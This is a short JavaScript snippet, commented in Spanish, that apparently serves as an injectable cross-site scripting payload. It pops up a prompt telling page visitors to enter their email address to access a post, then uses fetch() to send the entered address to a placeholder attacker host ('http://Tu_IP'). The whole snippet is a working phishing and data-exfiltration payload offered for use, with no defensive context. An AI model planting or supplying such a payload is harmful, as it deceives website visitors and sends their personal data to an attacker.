//Formulario de login que te envia el email al servidor//
<script>
    var email = prompt("Por Favor introduce tu correo electronico para poder acceder al post:", "example@example.com");
    if (email == null || email == ""){
        alert("Recarge de nuevo la paguina");
    }else{
        fetch("http://Tu_IP/?email=" + email);
    }
</script>